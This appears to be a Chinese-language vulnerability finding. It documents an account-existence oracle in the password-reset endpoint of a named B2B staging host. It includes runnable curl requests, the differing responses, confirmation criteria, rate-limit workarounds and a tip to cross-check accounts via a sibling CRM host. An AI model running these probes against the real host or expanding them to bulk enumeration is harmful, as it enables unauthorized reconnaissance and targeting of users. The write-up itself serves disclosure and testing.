# platformExlr8 B2B 找回密码接口的账号枚举 oracle（文案 + 字节数双差分）

## 0. 适用面与前置

- 目标为 platformExlr8 系 B2B 用户服务：`POST /v1/users/b2b/request-password-reset`，`Content-Type: application/json`
- 零账号即可调用（本身就是「忘记密码」入口）；**只用自己的可控邮箱做阳性样本**，不要拿他人邮箱批量试
- `curl --noproxy '*'` 直连；串行 ≥2s
- 需要一枚**真实存在**的账号作对照（自控注册的 B2B 账号）+ 一枚**确定不存在**的邮箱作负样本

## 1. 复现

```bash
H=https://stage-platform-exlr8.exlr8now.com
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

# ① 阳性样本：确实存在的账号（自控邮箱）
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$H/v1/users/b2b/request-password-reset" -H "$J" \
  -d '{"email":"<自控真实账号邮箱>"}' \
  -D h1.txt -o b1.json -w '%{http_code}|%{size_download}\n'
cat b1.json

# ② 阴性样本：同域随机不存在的邮箱
curl -sS -k --noproxy '*' -A "$UA" -X POST \
  "$H/v1/users/b2b/request-password-reset" -H "$J" \
  -d '{"email":"no-such-user-<rand>@example.com"}' \
  -D h2.txt -o b2.json -w '%{http_code}|%{size_download}\n'
cat b2.json
```

实测差分为（同一入口、HTTP 状态码相同、仅文案与字节数不同）：

| 样本 | 状态 | 字节数 | 响应文案 |
|---|---|---|---|
| 存在的账号 | 200 | **70** | `Password reset OTP has been sent to your email address.` |
| 不存在的邮箱 | 200 | **96** | `If the email exists in our system, you will receive a password reset OTP shortly.` |

## 2. 判据

三条同时成立：

1. 两种样本都返回同一 HTTP 状态码（此处 200），**但响应体文案不同**；
2. 字节数可稳定复现地差一截（此处 70B vs 96B，差 26B，主要来自「已发送」与「如果存在」的措辞差）；
3. **阳性分支真的发信**：用一次性邮箱（mail.tm 等）注册的账号收到真实 OTP 邮件 ⇒ 证明该分支不是"永远这样说"，差分是真实的状态泄漏。

第 3 条是关键，缺了它只能算「文案不一致」，不能断言是 oracle。

## 3. 影响与定级

- **low**：可零凭据判定任意邮箱是否已注册（B2B 账号存在性），为后续针对性口令验证 / 社会工程提供命中名单；单发无破坏性。
- 收敛边界：仅账号枚举，未取得会话、OTP、密码或后台权限；不要把「文案不同」写成「可重置他人密码」。
- 建议的合规收尾：只验证自控账号，记录 1 组阳性 + 1 组阴性即停，不做批量枚举（可枚举性已由单组差分证明，无需扩大样本）。

## 4. 失败常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 两种样本返回完全同一文案 | 该部署已统一文案（正确做法），本条不成立；换同族其它实例再试 |
| 阳性样本也返回「If the email exists...」 | 你的"存在账号"其实不存在（未激活 / 域名不同 / 拼错），换自控账号重新确认 |
| 401 / 403 | 该入口需前置会话或来源校验，先看前端调用链再试 |
| 429 | 有频控：放慢到 ≥5s，一轮只打 2 发（1 阳 1 阴）即可定性 |
| 000 / TLS EOF | 走了代理，改 `--noproxy '*'` |

## 5. 同族线索

同一 platformExlr8 平台另有 `stage-platform-kstore-crm.kstore.global`（CRM 面，见 kb#27371）。B2B 用户面与 CRM 面共用平台族，若本入口在别的实例上文案已统一，可先去 CRM 侧确认账号是否存在，再回到本接口复核差分是否仍成立。